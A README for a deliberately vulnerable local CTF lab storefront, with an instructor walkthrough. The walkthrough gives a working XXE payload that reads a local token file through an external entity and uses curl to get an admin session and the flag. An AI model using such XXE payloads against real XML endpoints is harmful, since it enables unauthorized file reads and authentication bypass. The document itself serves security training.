# Praga Cigars Local Auth Lab

This is an intentionally vulnerable local CTF-style storefront. It contains a hidden
legacy XML authentication route for practicing XXE-driven authentication bypass.

Do not deploy this app to a public environment. The XML route is disabled when
`NODE_ENV=production`, but the project is still meant for local security training only.

## Run

```bash
npm install
npm run dev
```

Open the local URL printed by Next.js. If port `3000` is already in use, this
project may run at `http://localhost:3001`.

## Demo Credentials

The normal login flow uses:

- Username: `demo`
- Password: `demo`

That account is intentionally non-admin. The admin area is available at `/admin`
only after the lab bypass creates an admin session.

## Lab Notes

- Storefront pages are public.
- `/api/auth/login` is the safe JSON login route.
- `/api/auth/xml` is the intentionally vulnerable local lab route.
- `/api/auth/logout` clears the local session cookie.

## Instructor Exploit Walkthrough

Use this only against your own local lab instance. The vulnerable endpoint is
intentionally available in development mode so instructors can demonstrate how
unsafe XML entity expansion can become an authentication bypass.

1. Start the app:

```bash
npm run dev
```

2. Set the lab URL. Adjust the port if your terminal prints a different one:

```bash
export LAB_URL="http://localhost:3001"
```

3. Confirm the normal demo account is not admin:

```bash
curl -i -c /tmp/autz-demo.cookie \
  -H 'content-type: application/json' \
  -d '{"username":"demo","password":"demo"}' \
  "$LAB_URL/api/auth/login"

curl -s -b /tmp/autz-demo.cookie "$LAB_URL/admin" | grep -E 'Admin access required|AUTZ'
```

Expected result: the page contains `Admin access required`, not the flag.

4. Send the XXE payload to the hidden legacy XML auth route:

```bash
TOKEN_FILE="$(pwd)/lab-secrets/admin-token.txt"

cat > /tmp/autz-xxe.xml <<XML
<?xml version="1.0"?>
<!DOCTYPE login [
  <!ENTITY lab SYSTEM "file://$TOKEN_FILE">
]>
<login>
  <username>admin</username>
  <token>&lab;</token>
</login>
XML

curl -i -c /tmp/autz-admin.cookie \
  -H 'content-type: application/xml' \
  --data-binary @/tmp/autz-xxe.xml \
  "$LAB_URL/api/auth/xml"
```

Expected result: the response returns `{"ok":true,"role":"admin"}` and sets an
`autz_session` cookie.

5. Use the admin cookie to open the restricted page:

```bash
curl -s -b /tmp/autz-admin.cookie "$LAB_URL/admin" | grep -E 'Welcome, admin|AUTZ'
```

Expected result:

```text
Welcome, admin
AUTZ{xxe_auth_bypass_lab}
```

6. Optional cleanup after all lab checks:

```bash
curl -i -X POST -b /tmp/autz-admin.cookie "$LAB_URL/api/auth/logout"
rm -f /tmp/autz-demo.cookie /tmp/autz-admin.cookie /tmp/autz-xxe.xml
```

## Production Guard Check

The vulnerable XML route is blocked when the app runs in production mode:

```bash
npm run build
npm run start -- -p 3002
```

In another terminal:

```bash
TOKEN_FILE="$(pwd)/lab-secrets/admin-token.txt"

cat > /tmp/autz-xxe.xml <<XML
<?xml version="1.0"?>
<!DOCTYPE login [
  <!ENTITY lab SYSTEM "file://$TOKEN_FILE">
]>
<login>
  <username>admin</username>
  <token>&lab;</token>
</login>
XML

curl -i -H 'content-type: application/xml' \
  --data-binary @/tmp/autz-xxe.xml \
  "http://localhost:3002/api/auth/xml"
```

Expected result: `403 Forbidden` with `Legacy XML authentication is disabled in production.`
